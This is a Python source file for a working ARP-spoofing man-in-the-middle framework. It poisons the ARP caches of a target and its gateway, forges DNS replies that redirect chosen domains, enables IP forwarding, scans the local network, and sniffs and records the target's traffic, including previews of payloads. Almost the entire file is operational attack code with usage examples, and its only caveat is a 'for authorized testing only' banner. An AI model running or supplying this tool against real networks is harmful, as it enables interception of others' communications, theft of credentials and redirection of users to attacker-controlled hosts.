#!/usr/bin/env python3
"""
Advanced ARP Spoofer & MITM Framework
======================================
ARP spoofing tool with DNS spoofing, packet forwarding, target discovery,
gateway detection, and traffic logging capabilities.

Features:
  - ARP cache poisoning for MITM attacks
  - Automatic gateway detection
  - Network scanning / target auto-discovery
  - DNS spoofing (redirect domains to custom IPs)
  - Packet forwarding (sysctl-based)
  - Traffic logging with protocol analysis
  - Colored terminal display
  - Automatic ARP table restoration on exit
  - Configurable attack intervals and parameters

Dependencies:
  pip install scapy requests colorama

Usage:
  sudo python3 arp_spoofer.py [options]

Author: CyberSec Toolkit
License: MIT (for authorized testing only)
"""

import argparse
import datetime
import json
import logging
import os
import platform
import signal
import subprocess
import sys
import threading
import time
from collections import defaultdict
from typing import Dict, List, Optional, Set, Tuple

try:
    from scapy.all import (
        ARP, DNS, DNSQR, DNSRR, Ether, IP, Raw, TCP, UDP,
        conf, get_if_addr, get_if_hwaddr, getmacbyip, sr1, send,
        sendp, sniff, wrpcap, ICMP, sr
    )
except ImportError:
    print("[!] Scapy not installed. Run: pip install scapy")
    sys.exit(1)

try:
    from colorama import Fore, Style, init as colorama_init
    colorama_init(autoreset=True)
    HAS_COLOR = True
except ImportError:
    HAS_COLOR = False
    class Fore:
        RED = GREEN = YELLOW = BLUE = MAGENTA = CYAN = WHITE = RESET = ""
    class Style:
        BRIGHT = DIM = RESET = ""

# ─── Constants ────────────────────────────────────────────────────────────────

VERSION = "2.1.0"
LOG_FORMAT = "%(asctime)s [%(levelname)s] %(message)s"
TRAFFIC_LOG = "traffic.log"
DEFAULT_INTERVAL = 2.0  # seconds between ARP packets
ARP_OP_REQUEST = 1
ARP_OP_REPLY = 2


# ─── Utility Functions ────────────────────────────────────────────────────────

def get_default_gateway() -> Optional[str]:
    """Detect the default gateway IP address."""
    try:
        if platform.system() == "Windows":
            output = subprocess.check_output("ipconfig", shell=True).decode(errors="ignore")
            for line in output.split("\n"):
                if "Default Gateway" in line or "default gateway" in line:
                    parts = line.split(":")
                    if len(parts) >= 2:
                        gw = parts[1].strip()
                        if gw and gw != "0.0.0.0":
                            return gw
        else:
            # Linux / macOS
            output = subprocess.check_output(
                "ip route show default 2>/dev/null || route -n 2>/dev/null",
                shell=True
            ).decode(errors="ignore")
            for line in output.split("\n"):
                if "default" in line or "0.0.0.0" in line:
                    parts = line.split()
                    for i, p in enumerate(parts):
                        if p == "via" or (p == "0.0.0.0" and i + 2 < len(parts)):
                            gw = parts[i + 1] if p == "via" else parts[2]
                            if gw.count(".") == 3:
                                return gw
    except Exception:
        pass
    return None


def enable_ip_forwarding() -> bool:
    """Enable IP forwarding for packet relaying."""
    try:
        if platform.system() == "Windows":
            # Windows: enable via registry (requires admin)
            subprocess.run(
                'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Services\\Tcpip\\Parameters" '
                '/v IPEnableRouter /t REG_DWORD /d 1 /f',
                shell=True, check=True, capture_output=True
            )
        else:
            subprocess.run(["sysctl", "-w", "net.ipv4.ip_forward=1"],
                           check=True, capture_output=True)
        return True
    except Exception:
        return False


def disable_ip_forwarding() -> bool:
    """Disable IP forwarding."""
    try:
        if platform.system() == "Windows":
            subprocess.run(
                'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Services\\Tcpip\\Parameters" '
                '/v IPEnableRouter /t REG_DWORD /d 0 /f',
                shell=True, check=True, capture_output=True
            )
        else:
            subprocess.run(["sysctl", "-w", "net.ipv4.ip_forward=0"],
                           check=True, capture_output=True)
        return True
    except Exception:
        return False


def get_mac(ip: str, timeout: int = 3) -> Optional[str]:
    """Get MAC address for an IP via ARP request."""
    try:
        mac = getmacbyip(ip, verbose=False)
        if mac:
            return mac
    except Exception:
        pass
    # Fallback: manual ARP request
    try:
        ans = sr1(ARP(pdst=ip), timeout=timeout, verbose=False)
        if ans and ans.haslayer(ARP):
            return ans[ARP].hwsrc
    except Exception:
        pass
    return None


# ─── Network Scanner ──────────────────────────────────────────────────────────

class NetworkScanner:
    """Discover hosts on the local network via ARP scanning."""

    def __init__(self, interface: Optional[str] = None):
        self.interface = interface
        self.found_hosts: Dict[str, dict] = {}

    def scan(self, target_range: str, timeout: int = 2) -> Dict[str, dict]:
        """
        ARP scan a network range.
        target_range: e.g. '192.168.1.0/24'
        """
        print(f"\n  {Fore.CYAN}[*] Scanning {target_range} ...{Style.RESET}")

        try:
            # Use scapy's arping for efficiency
            from scapy.all import arping
            ans, _ = arping(target_range, iface=self.interface, timeout=timeout, verbose=False)
            for sent, recv in ans:
                ip = recv.psrc
                mac = recv.hwsrc
                self.found_hosts[ip] = {"ip": ip, "mac": mac, "hostname": ""}
        except Exception as e:
            print(f"  {Fore.RED}[!] ARP scan failed: {e}{Style.RESET}")
            # Fallback: try ICMP ping sweep
            self._icmp_scan(target_range, timeout)

        # Try reverse DNS for hostnames
        import socket
        for ip in self.found_hosts:
            try:
                hostname = socket.gethostbyaddr(ip)[0]
                self.found_hosts[ip]["hostname"] = hostname
            except Exception:
                pass

        return self.found_hosts

    def _icmp_scan(self, target_range: str, timeout: int):
        """Fallback ICMP ping sweep."""
        import ipaddress
        try:
            net = ipaddress.ip_network(target_range, strict=False)
            threads = []
            results_lock = threading.Lock()

            def ping_host(ip_str):
                try:
                    pkt = IP(dst=ip_str) / ICMP()
                    ans = sr1(pkt, timeout=1, verbose=False)
                    if ans:
                        mac = get_mac(ip_str, timeout=1)
                        with results_lock:
                            self.found_hosts[ip_str] = {
                                "ip": ip_str,
                                "mac": mac or "Unknown",
                                "hostname": ""
                            }
                except Exception:
                    pass

            for host in net.hosts():
                t = threading.Thread(target=ping_host, args=(str(host),), daemon=True)
                threads.append(t)
                t.start()
                if len(threads) >= 100:
                    for t in threads:
                        t.join(timeout=timeout)
                    threads = []

            for t in threads:
                t.join(timeout=timeout)

        except Exception as e:
            print(f"  {Fore.RED}[!] ICMP scan also failed: {e}{Style.RESET}")

    def display_results(self):
        """Print discovered hosts in a table."""
        if not self.found_hosts:
            print(f"  {Fore.YELLOW}[!] No hosts found.{Style.RESET}")
            return

        print(f"\n  {Fore.GREEN}{Style.BRIGHT}{'IP Address':<18} {'MAC Address':<20} {'Hostname'}{Style.RESET}")
        print(f"  {'─' * 60}")
        for ip, info in sorted(self.found_hosts.items()):
            mac = info.get("mac", "?")
            host = info.get("hostname", "")
            print(f"  {ip:<18} {mac:<20} {host}")
        print(f"\n  {Fore.CYAN}Found {len(self.found_hosts)} host(s).{Style.RESET}\n")


# ─── DNS Spoofer ──────────────────────────────────────────────────────────────

class DNSSpoofer:
    """
    DNS spoofing module: intercepts DNS queries and sends forged responses
    redirecting specified domains to attacker-controlled IPs.
    """

    def __init__(self, spoof_rules: Dict[str, str], attacker_ip: str):
        """
        spoof_rules: dict mapping domain -> fake IP
            e.g. {"example.com": "10.0.0.1", "google.com": "10.0.0.1"}
        attacker_ip: our IP for forged responses
        """
        self.rules = spoof_rules
        self.attacker_ip = attacker_ip
        self.spoofed_count = 0
        self._lock = threading.Lock()
        self.logger = logging.getLogger("dns_spoofer")

    def process_packet(self, pkt) -> Optional[str]:
        """
        Check if packet is a DNS query matching our rules.
        Returns spoof info string if spoofed, None otherwise.
        """
        if not (pkt.haslayer(DNS) and pkt.haslayer(DNSQR)):
            return None

        dns = pkt[DNS]
        if dns.qr != 0:  # Not a query
            return None

        try:
            qname = dns.qd.qname.decode().rstrip(".")
        except Exception:
            return None

        # Check rules (support wildcard: *.example.com)
        target_ip = None
        for domain, ip in self.rules.items():
            if domain.startswith("*."):
                # Wildcard: match *.domain.com and domain.com
                base = domain[2:]
                if qname == base or qname.endswith("." + base):
                    target_ip = ip
                    break
            elif qname == domain:
                target_ip = ip
                break

        if target_ip is None:
            return None

        # Craft forged DNS response
        try:
            src_ip = pkt[IP].src
            dst_ip = pkt[IP].dst
            src_port = pkt[UDP].sport

            forged = (
                IP(src=dst_ip, dst=src_ip) /
                UDP(sport=53, dport=src_port) /
                DNS(
                    id=dns.id,
                    qr=1,           # Response
                    aa=1,           # Authoritative
                    qd=dns.qd,
                    an=DNSRR(
                        rrname=dns.qd.qname,
                        type="A",
                        ttl=300,
                        rdata=target_ip
                    )
                )
            )

            send(forged, verbose=False)

            with self._lock:
                self.spoofed_count += 1

            msg = f"DNS spoofed: {qname} → {target_ip} (requested by {src_ip})"
            self.logger.warning(msg)
            return msg

        except Exception as e:
            self.logger.debug(f"DNS spoof error for {qname}: {e}")
            return None


# ─── ARP Spoofing Engine ─────────────────────────────────────────────────────

class ARPSpoofer:
    """
    Core ARP spoofing engine with MITM capabilities.
    Performs bidirectional ARP cache poisoning between target and gateway.
    """

    def __init__(self, args: argparse.Namespace):
        self.args = args
        self.attacker_ip: str = ""
        self.attacker_mac: str = ""
        self.gateway_ip: str = args.gateway
        self.gateway_mac: str = ""
        self.target_ip: str = args.target
        self.target_mac: str = ""
        self.running = False
        self.packets_sent = 0
        self.packets: list = []
        self._lock = threading.Lock()

        # DNS spoofer
        self.dns_spoofer: Optional[DNSSpoofer] = None

        # Traffic stats
        self.traffic_stats: Dict[str, int] = defaultdict(int)

        # Logging
        logging.basicConfig(
            level=logging.DEBUG if args.debug else logging.INFO,
            format=LOG_FORMAT,
            filename=args.log_file if args.log_file else None,
        )
        self.logger = logging.getLogger("arp_spoofer")

        # Traffic logger
        self.traffic_logger = logging.getLogger("traffic")
        if args.traffic_log:
            handler = logging.FileHandler(args.traffic_log, encoding="utf-8")
            handler.setFormatter(logging.Formatter(LOG_FORMAT))
            self.traffic_logger.addHandler(handler)
            self.traffic_logger.setLevel(logging.INFO)

    def _print_banner(self):
        banner = f"""{Fore.RED}{Style.BRIGHT}
  ╔═══════════════════════════════════════════════════════╗
  ║          Advanced ARP Spoofer v{VERSION}                 ║
  ║              MITM Attack Framework                    ║
  ║                                                       ║
  ║  ⚠  FOR AUTHORIZED SECURITY TESTING ONLY  ⚠           ║
  ╚═══════════════════════════════════════════════════════╝{Style.RESET}
"""
        print(banner)

    def _resolve_targets(self) -> bool:
        """Resolve MAC addresses for target and gateway."""
        self.attacker_ip = get_if_addr(conf.iface)
        self.attacker_mac = get_if_hwaddr(conf.iface)

        print(f"  {Fore.CYAN}[*] Attacker:{Style.RESET}  {self.attacker_ip} ({self.attacker_mac})")
        print(f"  {Fore.CYAN}[*] Interface:{Style.RESET} {conf.iface}")

        # Gateway
        if not self.gateway_ip:
            print(f"  {Fore.YELLOW}[*] Auto-detecting gateway...{Style.RESET}")
            self.gateway_ip = get_default_gateway()
            if not self.gateway_ip:
                print(f"  {Fore.RED}[!] Could not detect gateway. Specify with -g.{Style.RESET}")
                return False

        print(f"  {Fore.CYAN}[*] Gateway:{Style.RESET}   {self.gateway_ip}", end="")
        self.gateway_mac = get_mac(self.gateway_ip) or ""
        if not self.gateway_mac:
            print(f" {Fore.RED}(MAC not resolved!){Style.RESET}")
            return False
        print(f" ({self.gateway_mac})")

        # Target
        print(f"  {Fore.CYAN}[*] Target:{Style.RESET}    {self.target_ip}", end="")
        self.target_mac = get_mac(self.target_ip) or ""
        if not self.target_mac:
            print(f" {Fore.RED}(MAC not resolved!){Style.RESET}")
            return False
        print(f" ({self.target_mac})")

        return True

    def _spoof_arp(self, target_ip: str, target_mac: str,
                   spoof_ip: str, spoof_mac: str):
        """Send a single ARP spoof packet."""
        pkt = Ether(dst=target_mac) / ARP(
            op=ARP_OP_REPLY,
            psrc=spoof_ip,
            pdst=target_ip,
            hwsrc=spoof_mac,
            hwdst=target_mac
        )
        sendp(pkt, iface=self.args.interface, verbose=False)

        with self._lock:
            self.packets_sent += 2  # Two directions

    def _restore_arp(self):
        """Restore ARP tables to their original state."""
        print(f"\n  {Fore.YELLOW}[*] Restoring ARP tables...{Style.RESET}")

        # Restore target: tell it the real gateway MAC
        for _ in range(5):
            try:
                pkt = Ether(dst=self.target_mac) / ARP(
                    op=ARP_OP_REPLY,
                    psrc=self.gateway_ip,
                    pdst=self.target_ip,
                    hwsrc=self.gateway_mac,
                    hwdst=self.target_mac
                )
                sendp(pkt, iface=self.args.interface, verbose=False)

                # Restore gateway: tell it the real target MAC
                pkt = Ether(dst=self.gateway_mac) / ARP(
                    op=ARP_OP_REPLY,
                    psrc=self.target_ip,
                    pdst=self.gateway_ip,
                    hwsrc=self.target_mac,
                    hwdst=self.gateway_mac
                )
                sendp(pkt, iface=self.args.interface, verbose=False)
            except Exception:
                pass
            time.sleep(0.5)

        print(f"  {Fore.GREEN}[✓] ARP tables restored.{Style.RESET}")

    def _spoof_loop(self):
        """Main ARP spoofing loop."""
        interval = self.args.interval
        print(f"\n  {Fore.RED}[!] ARP spoofing started (interval: {interval}s){Style.RESET}\n")

        while self.running:
            try:
                # Tell target we are the gateway
                self._spoof_arp(
                    self.target_ip, self.target_mac,
                    self.gateway_ip, self.attacker_mac
                )
                # Tell gateway we are the target
                self._spoof_arp(
                    self.gateway_ip, self.gateway_mac,
                    self.target_ip, self.attacker_mac
                )

                ts = datetime.datetime.now().strftime("%H:%M:%S")
                with self._lock:
                    count = self.packets_sent
                print(f"  {Style.DIM}{ts}{Style.RESET} "
                      f"{Fore.MAGENTA}[ARP]{Style.RESET} "
                      f"Sent spoof packets (total: {count})")

            except Exception as e:
                self.logger.error(f"Spoof error: {e}")

            time.sleep(interval)

    def _traffic_monitor(self):
        """Monitor and log traffic between target and gateway."""
        print(f"  {Fore.CYAN}[*] Traffic monitoring active...{Style.RESET}\n")

        def _process(pkt):
            if not self.running:
                return
            if pkt.haslayer(IP):
                src = pkt[IP].src
                dst = pkt[IP].dst

                # Only log traffic involving our target
                if src != self.target_ip and dst != self.target_ip:
                    return

                proto = "OTHER"
                info = ""

                if pkt.haslayer(TCP):
                    dport = pkt[TCP].dport
                    sport = pkt[TCP].sport
                    ports = {80: "HTTP", 443: "HTTPS", 21: "FTP", 23: "TELNET",
                             25: "SMTP", 53: "DNS", 22: "SSH"}
                    proto = ports.get(dport, ports.get(sport, "TCP"))
                    info = f"{sport} → {dport}"

                    if pkt.haslayer(Raw):
                        try:
                            preview = pkt[Raw].load[:80].decode("utf-8", errors="replace")
                            info += f" | {preview.strip()[:60]}"
                        except Exception:
                            pass

                elif pkt.haslayer(UDP):
                    if pkt.haslayer(DNS):
                        proto = "DNS"
                        if pkt[DNS].qr == 0:
                            try:
                                qname = pkt[DNS].qd.qname.decode()
                                info = f"Query: {qname}"
                            except Exception:
                                pass
                    else:
                        proto = "UDP"
                        info = f"{pkt[UDP].sport} → {pkt[UDP].dport}"

                elif pkt.haslayer(ICMP):
                    proto = "ICMP"
                    info = f"Type {pkt[ICMP].type}"

                with self._lock:
                    self.traffic_stats[proto] += 1

                if self.args.log_traffic:
                    self.traffic_logger.info(f"{proto} {src} → {dst} {info}")

                # Log to PCAP
                with self._lock:
                    self.packets.append(pkt)

        try:
            sniff(
                iface=self.args.interface,
                filter=f"host {self.target_ip}",
                prn=_process,
                store=False,
                stop_filter=lambda _: not self.running,
            )
        except Exception as e:
            if self.running:
                self.logger.error(f"Traffic monitor error: {e}")

    def _dns_spoof_loop(self):
        """DNS spoofing interceptor thread."""
        if not self.dns_spoofer:
            return

        print(f"  {Fore.YELLOW}[*] DNS spoofing active for: "
              f"{', '.join(self.dns_spoofer.rules.keys())}{Style.RESET}\n")

        def _process(pkt):
            if not self.running:
                return
            result = self.dns_spoofer.process_packet(pkt)
            if result:
                print(f"  {Fore.YELLOW}[DNS-SPOOF]{Style.RESET} {result}")

        try:
            sniff(
                iface=self.args.interface,
                filter=f"udp port 53 and src {self.target_ip}",
                prn=_process,
                store=False,
                stop_filter=lambda _: not self.running,
            )
        except Exception as e:
            if self.running:
                self.logger.error(f"DNS spoof error: {e}")

    def _display_stats(self):
        """Print final session statistics."""
        print(f"\n{Fore.CYAN}{Style.BRIGHT}{'═' * 55}")
        print(f"  Session Statistics")
        print(f"{'═' * 55}{Style.RESET}")
        print(f"  ARP packets sent:  {self.packets_sent}")
        print(f"  DNS spoofed:       {self.dns_spoofer.spoofed_count if self.dns_spoofer else 0}")
        print(f"  PCAP packets:      {len(self.packets)}")
        if self.traffic_stats:
            print(f"\n  Traffic breakdown:")
            for proto, count in sorted(self.traffic_stats.items(), key=lambda x: -x[1]):
                print(f"    {proto:<10}: {count}")
        print(f"{Fore.CYAN}{'═' * 55}{Style.RESET}\n")

    def start(self):
        """Execute the ARP spoofing attack."""
        self._print_banner()

        # Auto-discover targets if requested
        if self.args.discover:
            scanner = NetworkScanner(self.args.interface)
            range_to_scan = self.args.discover_range
            if not range_to_scan:
                # Derive from gateway
                parts = self.gateway_ip.rsplit(".", 1)
                if len(parts) == 2:
                    range_to_scan = parts[0] + ".0/24"
                else:
                    range_to_scan = self.target_ip.rsplit(".", 1)[0] + ".0/24"
            scanner.scan(range_to_scan)
            scanner.display_results()

        # Resolve MAC addresses
        if not self._resolve_targets():
            print(f"\n  {Fore.RED}[!] Failed to resolve targets. Exiting.{Style.RESET}")
            sys.exit(1)

        # Set up DNS spoofing
        if self.args.dns_spoof:
            rules = {}
            for rule in self.args.dns_spoof:
                parts = rule.split("=")
                if len(parts) == 2:
                    rules[parts[0]] = parts[1]
                else:
                    rules[rule] = self.attacker_ip
            if rules:
                self.dns_spoofer = DNSSpoofer(rules, self.attacker_ip)

        # Enable IP forwarding
        if self.args.forward:
            print(f"  {Fore.CYAN}[*] Enabling IP forwarding...{Style.RESET}")
            if enable_ip_forwarding():
                print(f"  {Fore.GREEN}[✓] IP forwarding enabled.{Style.RESET}")
            else:
                print(f"  {Fore.YELLOW}[!] Could not enable IP forwarding automatically.{Style.RESET}")
                print(f"      Run manually: sysctl -w net.ipv4.ip_forward=1")

        # Print attack configuration
        print(f"\n  {Fore.RED}{Style.BRIGHT}Attack Configuration:{Style.RESET}")
        print(f"    Target:    {self.target_ip} ({self.target_mac})")
        print(f"    Gateway:   {self.gateway_ip} ({self.gateway_mac})")
        print(f"    Forward:   {'yes' if self.args.forward else 'no'}")
        print(f"    DNS Spoof: {'yes' if self.dns_spoofer else 'no'}")
        print(f"    Interval:  {self.args.interval}s")
        print(f"    PCAP:      {self.args.pcap or 'disabled'}")

        # Set up signal handlers
        self.running = True

        def _cleanup(sig=None, frame=None):
            self.running = False
            print(f"\n  {Fore.YELLOW}[*] Shutting down...{Style.RESET}")
            self._restore_arp()
            if self.args.forward:
                disable_ip_forwarding()
                print(f"  {Fore.GREEN}[✓] IP forwarding disabled.{Style.RESET}")
            if self.args.pcap and self.packets:
                try:
                    wrpcap(self.args.pcap, self.packets)
                    print(f"  {Fore.GREEN}[✓] PCAP saved to {self.args.pcap}{Style.RESET}")
                except Exception as e:
                    print(f"  {Fore.RED}[!] PCAP error: {e}{Style.RESET}")
            self._display_stats()
            sys.exit(0)

        signal.signal(signal.SIGINT, _cleanup)
        if hasattr(signal, "SIGTERM"):
            signal.signal(signal.SIGTERM, _cleanup)

        # Start attack threads
        threads = []

        # ARP spoofing thread
        t_spoof = threading.Thread(target=self._spoof_loop, daemon=True)
        t_spoof.start()
        threads.append(t_spoof)

        # Traffic monitoring thread
        if self.args.monitor:
            t_traffic = threading.Thread(target=self._traffic_monitor, daemon=True)
            t_traffic.start()
            threads.append(t_traffic)

        # DNS spoofing thread
        if self.dns_spoofer:
            t_dns = threading.Thread(target=self._dns_spoof_loop, daemon=True)
            t_dns.start()
            threads.append(t_dns)

        # Keep main thread alive
        try:
            while self.running:
                time.sleep(1)
        except KeyboardInterrupt:
            _cleanup()


# ─── CLI Argument Parsing ─────────────────────────────────────────────────────

def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description=f"Advanced ARP Spoofer & MITM Framework v{VERSION}",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Basic ARP spoof (target ↔ gateway)
  sudo python3 arp_spoofer.py -t 192.168.1.100

  # Specify gateway manually
  sudo python3 arp_spoofer.py -t 192.168.1.100 -g 192.168.1.1

  # With DNS spoofing (redirect domains)
  sudo python3 arp_spoofer.py -t 192.168.1.100 \\
      --dns-spoof example.com=10.0.0.1 "*.google.com=10.0.0.1"

  # With traffic monitoring and PCAP
  sudo python3 arp_spoofer.py -t 192.168.1.100 --monitor -w capture.pcap

  # Auto-discover network, then attack
  sudo python3 arp_spoofer.py -t 192.168.1.100 --discover

  # Custom interval, no IP forwarding
  sudo python3 arp_spoofer.py -t 192.168.1.100 --interval 5 --no-forward
"""
    )

    parser.add_argument("-t", "--target", required=True,
                        help="Target IP address")
    parser.add_argument("-g", "--gateway", default=None,
                        help="Gateway IP (auto-detected if omitted)")
    parser.add_argument("-i", "--interface", default=None,
                        help="Network interface to use")

    attack = parser.add_argument_group("Attack Options")
    attack.add_argument("--interval", type=float, default=DEFAULT_INTERVAL,
                        help=f"Seconds between ARP spoof packets (default: {DEFAULT_INTERVAL})")
    attack.add_argument("--no-forward", dest="forward", action="store_false",
                        default=True,
                        help="Disable IP forwarding")

    dns_group = parser.add_argument_group("DNS Spoofing")
    dns_group.add_argument("--dns-spoof", nargs="+", metavar="DOMAIN[=IP]",
                           help="DNS domains to spoof (e.g., example.com=10.0.0.1)")

    discovery = parser.add_argument_group("Discovery")
    discovery.add_argument("--discover", action="store_true",
                           help="Scan network before attacking")
    discovery.add_argument("--discover-range", metavar="CIDR",
                           help="Network range to scan (e.g., 192.168.1.0/24)")

    monitor_group = parser.add_argument_group("Monitoring")
    monitor_group.add_argument("--monitor", action="store_true",
                               help="Enable traffic monitoring")
    monitor_group.add_argument("-w", "--pcap", metavar="FILE",
                               help="Save captured traffic to PCAP file")
    monitor_group.add_argument("--log-traffic", action="store_true",
                               help="Log traffic to file")

    output = parser.add_argument_group("Output")
    output.add_argument("--traffic-log", default=TRAFFIC_LOG, metavar="FILE",
                        help=f"Traffic log file (default: {TRAFFIC_LOG})")
    output.add_argument("--log-file", metavar="FILE",
                        help="Application log file")
    output.add_argument("--debug", action="store_true",
                        help="Enable debug logging")

    return parser.parse_args()


# ─── Entry Point ──────────────────────────────────────────────────────────────

def main():
    args = parse_args()
    spoofer = ARPSpoofer(args)
    spoofer.start()


if __name__ == "__main__":
    main()
